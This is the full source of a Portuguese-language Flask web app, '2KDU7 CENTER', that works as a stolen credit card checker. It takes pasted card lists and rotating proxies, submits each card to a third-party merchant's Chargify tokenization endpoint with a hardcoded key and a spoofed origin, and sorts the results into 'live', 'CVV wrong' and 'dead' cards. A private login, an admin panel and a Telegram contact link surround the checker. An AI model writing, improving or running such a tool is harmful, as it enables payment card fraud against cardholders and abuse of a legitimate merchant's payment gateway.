import sqlite3, requests, concurrent.futures, re, time, hashlib, json, random
from flask import Flask, render_template_string, request, jsonify, session, redirect, url_for
from functools import wraps

app = Flask(__name__)
app.secret_key = "2kdu7_final_fixed_2025" 

# --- CONFIGURAÇÕES GERAIS ---
BG_URL = "https://i.postimg.cc/XGZQy7FH/photo-2025-07-26-15-25-13.jpg"
GATE_URL = 'https://tiny-technologies.chargify.com/js/tokens.json'
CHJS_KEY = "chjs_ttrqqj8qf3f29ccwjc6kf7fq" 
TELEGRAM_LINK = "https://t.me/doiskdu7" 

# --- BANCO DE DATOS ---
def init_db():
    conn = sqlite3.connect('usuarios.db')
    cursor = conn.cursor()
    cursor.execute('CREATE TABLE IF NOT EXISTS users (id INTEGER PRIMARY KEY AUTOINCREMENT, user TEXT, password TEXT, role TEXT)')
    if not cursor.execute("SELECT * FROM users WHERE user='admin'").fetchone():
        cursor.execute("INSERT INTO users (user, password, role) VALUES ('admin', '123456', 'admin')")
    conn.commit()
    conn.close()

init_db()

# --- AUXILIARES ---
def login_required(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if 'user' not in session: return redirect(url_for('login'))
        return f(*args, **kwargs)
    return decorated_function

def admin_required(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if session.get('role') != 'admin': return "Acesso Negado", 403
        return f(*args, **kwargs)
    return decorated_function

def gerar_hash(credit_card):
    sep = "ﾠ"
    excluded_fields = ['three_ds_token', 'vault_token', 'customer_vault_token', 'device_data']
    filtered = {k: v for k, v in sorted(credit_card.items()) if k not in excluded_fields}
    joined = sep.join(str(v) for v in filtered.values())
    return hashlib.sha1(joined.encode()).hexdigest()

def check_one(line, proxy_str=None):
    try:
        parts = line.split('|')
        if len(parts) < 4: return line, 'die', 'Formato Invalido'
        cc, mes, ano, cvv = [p.strip() for p in parts]
        ano_f = f"20{ano}" if len(ano) == 2 else ano
        
        proxies = None
        if proxy_str:
            p_parts = proxy_str.split(':')
            proxy_url = f"http://{proxy_str}" if len(p_parts) == 2 else f"http://{p_parts[2]}:{p_parts[3]}@{p_parts[0]}:{p_parts[1]}"
            proxies = {"http": proxy_url, "https": proxy_url}

        card_data = {"full_number": cc, "expiration_month": str(int(mes)), "expiration_year": ano_f, "cvv": cvv}
        payload = {"key": CHJS_KEY, "revision": "2025-04-24", "credit_card": card_data, "origin": "https://tiny.cloud", "h": gerar_hash(card_data)}

        r = requests.post(GATE_URL, json=payload, timeout=20, proxies=proxies)
        pay = r.text.lower()
        
        # --- RETORNO NO TERMINAL ADICIONADO AQUI ---
        print(f"DEBUG [{cc}]: {pay}") 

        if "exceeded maximum allowable attempts" in pay:
            return line, 'die', 'IP Bloqueado / Proxy Caiu'
        if '"token":"tok_' in pay: return line, 'live', 'Aprovada'
        if "security code is incorrect" in pay: return line, 'gg', 'CVV Incorreto'
        if "card was declined" in pay: return line, 'die', 'Card Declined'
        return line, 'die', 'Reprovada'
    except Exception as e:
        print(f"ERRO: {e}")
        return line, 'die', 'Erro Conexão'

# --- HTML MASTER ---
HTML_MASTER = """
<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <title>2KDU7 CENTER</title>
    <style>
        body { background: url('{{ bg }}') no-repeat center center fixed; background-size: cover; color: #d4af37; font-family: 'Segoe UI', sans-serif; display: flex; flex-direction: column; align-items: center; margin: 0; min-height: 100vh; }
        body::before { content: ""; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.88); z-index: -1; }
        .box { background: rgba(10, 10, 10, 0.95); border: 1px solid #d4af37; padding: 20px; border-radius: 8px; width: 95%; max-width: 1000px; margin-top: 10px; text-align: center; }
        .stats-top { display: flex; gap: 10px; justify-content: center; margin-bottom: 10px; }
        .stat-card { border: 1px solid #d4af37; padding: 5px 15px; border-radius: 4px; font-size: 13px; font-weight: bold; background: rgba(0,0,0,0.7); }
        textarea, input { width: 100%; background: #000; color: #d4af37; border: 1px solid #444; padding: 12px; margin-bottom: 10px; box-sizing: border-box; font-family: monospace; }
        button { width: 100%; padding: 12px; background: transparent; color: #d4af37; border: 1px solid #d4af37; cursor: pointer; font-weight: bold; margin-bottom: 5px; }
        .res-header { display: flex; justify-content: space-between; align-items: center; margin-bottom: 5px; font-size: 12px; font-weight: bold; }
        .res-box { background: #000; border: 1px solid #333; height: 350px; overflow-y: auto; padding: 10px; font-size: 12px; text-align: left; white-space: pre-wrap; font-family: 'Consolas', monospace; }
        .copy-btn { width: auto; padding: 2px 8px; font-size: 10px; background: #222; color: #d4af37; border: 1px solid #444; }
        .admin-nav { font-size: 12px; margin-bottom: 15px; }
        .admin-nav a { color: #d4af37; text-decoration: none; margin: 0 10px; font-weight: bold; }
        .tg-icon { position: fixed; bottom: 20px; right: 20px; width: 60px; z-index: 100; }
        table { width: 100%; color: #d4af37; border-collapse: collapse; margin-top: 20px; }
        th, td { border: 1px solid #444; padding: 10px; }
    </style>
</head>
<body>
    <a href="{{ tg_link }}" target="_blank"><img src="https://upload.wikimedia.org/wikipedia/commons/8/82/Telegram_logo.svg" class="tg-icon"></a>

    {% if page == 'login' %}
        <div class="box" style="max-width: 350px; margin-top: 15vh;">
            <h2>LOGIN PRIVADO</h2>
            <form method="POST">
                <input type="text" name="u" placeholder="USUÁRIO" required>
                <input type="password" name="p" placeholder="SENHA" required>
                <button type="submit">ENTRAR</button>
            </form>
        </div>
    {% elif page == 'admin' %}
        <div class="box" style="max-width: 800px;">
            <h2 style="font-size: 18px;">⚙️ PAINEL ADMIN - MUDAR SENHA / CRIAR</h2>
            <form method="POST" action="/admin/add" style="display: flex; gap: 5px; justify-content: center; margin-bottom: 20px;">
                <input type="text" name="new_u" placeholder="Nome do Usuário (ex: admin)" required style="width: 30%;">
                <input type="text" name="new_p" placeholder="Nova Senha" required style="width: 30%;">
                <button type="submit" style="width: auto; padding: 10px 20px;">SALVAR ALTERAÇÕES</button>
            </form>
            <table>
                <tr style="color: #d4af37;"><th>Usuário</th><th>Senha Atual</th><th>Ação</th></tr>
                {% for u in users %}
                <tr><td>{{ u[1] }}</td><td>{{ u[2] }}</td><td><a href="/admin/del/{{ u[0] }}" style="color:red; text-decoration:none;">Remover</a></td></tr>
                {% endfor %}
            </table>
            <br><a href="/" style="color:#d4af37; text-decoration:none; font-weight:bold;">← VOLTAR AO CHECKER</a>
        </div>
    {% else %}
        <h1 style="margin-top:20px;">2KDU7 CENTER</h1>
        
        <div class="stats-top">
            <div class="stat-card">TOTAL: <span id="count-total">0</span></div>
            <div class="stat-card" style="color:#00ff88;">LIVES: <span id="count-live">0</span></div>
            <div class="stat-card" style="color:#ffae00;">GG: <span id="count-gg">0</span></div>
            <div class="stat-card" style="color:#ff4444;">DIES: <span id="count-die">0</span></div>
        </div>

        <div class="admin-nav">
            <a href="/admin">⚙️ PAINEL ADMIN</a>
            <span style="color:#777;">Olá, {{ session['user'] }}</span>
        </div>

        <div class="box">
            <div style="display: flex; gap: 10px; margin-bottom: 10px;">
                <textarea id="proxies" placeholder="PROXIES (IP:PORTA)" style="height: 120px; width: 40%;"></textarea>
                <textarea id="lista" placeholder="4588XXXXXXXXXXXX|MM|AAAA|CVV" style="height: 120px; width: 60%;"></textarea>
            </div>
            
            <button id="btn-start" onclick="start()">INICIAR CHECK</button>
            <button id="btn-stop" onclick="stop()" style="display:none; color:red; border-color:red;">PARAR CHECK</button>

            <div style="display:grid; grid-template-columns: 1fr 1fr 1fr; gap: 15px; margin-top:15px;">
                <div>
                    <div class="res-header"><span style="color:#00ff88;">LIVES:</span><button class="copy-btn" onclick="copyToClipboard('out-live')">Copiar</button></div>
                    <div class="res-box" id="out-live" style="color:#00ff88;"></div>
                </div>
                <div>
                    <div class="res-header"><span style="color:#ffae00;">GG (CVV):</span><button class="copy-btn" onclick="copyToClipboard('out-gg')">Copiar</button></div>
                    <div class="res-box" id="out-gg" style="color:#ffae00;"></div>
                </div>
                <div>
                    <div class="res-header"><span style="color:#ff4444;">DIES:</span></div>
                    <div class="res-box" id="out-die" style="color:#ff4444;"></div>
                </div>
            </div>
            <div style="margin-top:15px;"><a href="/logout" style="color:#777; font-size:12px; text-decoration:none;">Sair</a></div>
        </div>

        <script>
            let isRunning = false;
            let cLive = 0, cGg = 0, cDie = 0;

            function stop() { isRunning = false; }
            function copyToClipboard(id) { navigator.clipboard.writeText(document.getElementById(id).innerText); alert('Copiado!'); }

            async function start() {
                const listaArea = document.getElementById('lista');
                let lines = listaArea.value.trim().split('\\n').filter(l => l.includes('|'));
                if (lines.length === 0) return alert('Cole uma lista!');

                cLive = 0; cGg = 0; cDie = 0;
                document.getElementById('count-live').innerText = '0';
                document.getElementById('count-gg').innerText = '0';
                document.getElementById('count-die').innerText = '0';
                document.getElementById('out-live').innerHTML = '';
                document.getElementById('out-gg').innerHTML = '';
                document.getElementById('out-die').innerHTML = '';
                document.getElementById('count-total').innerText = lines.length;

                isRunning = true;
                const btn = document.getElementById('btn-start');
                const btnStop = document.getElementById('btn-stop');
                
                btn.disabled = true;
                btn.innerText = "TESTANDO...";
                btnStop.style.display = 'block';

                const proxies = document.getElementById('proxies').value.trim().split('\\n').filter(p => p.length > 5);
                let currentLines = [...lines];

                for (let i = 0; i < lines.length; i++) {
                    if (!isRunning) break;
                    let line = lines[i].trim();
                    let proxy = proxies.length > 0 ? proxies[Math.floor(Math.random() * proxies.length)] : null;
                    
                    try {
                        const r = await fetch('/api/run', {
                            method: 'POST',
                            headers: {'Content-Type': 'application/json'},
                            body: JSON.stringify({ cc: line, proxy: proxy })
                        });
                        const d = await r.json();
                        
                        if(d.status === 'live') {
                            cLive++; document.getElementById('count-live').innerText = cLive;
                            document.getElementById('out-live').innerHTML += line + '\\n';
                        } else if(d.status === 'gg') {
                            cGg++; document.getElementById('count-gg').innerText = cGg;
                            document.getElementById('out-gg').innerHTML += line + ' [CVV Incorreto]\\n';
                        } else {
                            cDie++; document.getElementById('count-die').innerText = cDie;
                            document.getElementById('out-die').innerHTML += line + ' ['+d.msg+']\\n';
                        }
                        
                        currentLines.shift();
                        listaArea.value = currentLines.join('\\n');
                    } catch (e) { console.error(e); }
                }
                
                isRunning = false;
                btn.disabled = false;
                btn.innerText = "INICIAR CHECK";
                btnStop.style.display = 'none';
            }
        </script>
    {% endif %}
</body>
</html>
"""

@app.route("/login", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        u, p = request.form.get("u"), request.form.get("p")
        conn = sqlite3.connect('usuarios.db'); res = conn.execute("SELECT role FROM users WHERE user=? AND password=?", (u, p)).fetchone(); conn.close()
        if res: session['user'], session['role'] = u, res[0]; return redirect(url_for('index'))
    return render_template_string(HTML_MASTER, page='login', bg=BG_URL, tg_link=TELEGRAM_LINK)

@app.route("/")
@login_required
def index(): return render_template_string(HTML_MASTER, page='index', bg=BG_URL, tg_link=TELEGRAM_LINK)

@app.route("/admin")
@login_required
@admin_required
def admin_panel():
    conn = sqlite3.connect('usuarios.db'); users = conn.execute("SELECT * FROM users").fetchall(); conn.close()
    return render_template_string(HTML_MASTER, page='admin', bg=BG_URL, users=users, tg_link=TELEGRAM_LINK)

@app.route("/admin/add", methods=["POST"])
@login_required
@admin_required
def admin_add():
    u, p = request.form.get("new_u"), request.form.get("new_p")
    conn = sqlite3.connect('usuarios.db')
    user_exists = conn.execute("SELECT id FROM users WHERE user=?", (u,)).fetchone()
    if user_exists:
        conn.execute("UPDATE users SET password=? WHERE user=?", (p, u))
    else:
        conn.execute("INSERT INTO users (user, password, role) VALUES (?, ?, 'user')", (u, p))
    conn.commit(); conn.close()
    return redirect(url_for('admin_panel'))

@app.route("/admin/del/<int:id>")
@login_required
@admin_required
def admin_del(id):
    conn = sqlite3.connect('usuarios.db'); conn.execute("DELETE FROM users WHERE id=?", (id,)); conn.commit(); conn.close()
    return redirect(url_for('admin_panel'))

@app.route("/api/run", methods=["POST"])
@login_required
def run():
    data = request.get_json(); res, flag, msg = check_one(data.get("cc"), data.get("proxy"))
    return jsonify({"status": flag, "msg": msg})

@app.route("/logout")
def logout(): session.clear(); return redirect(url_for('login'))

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5000) 


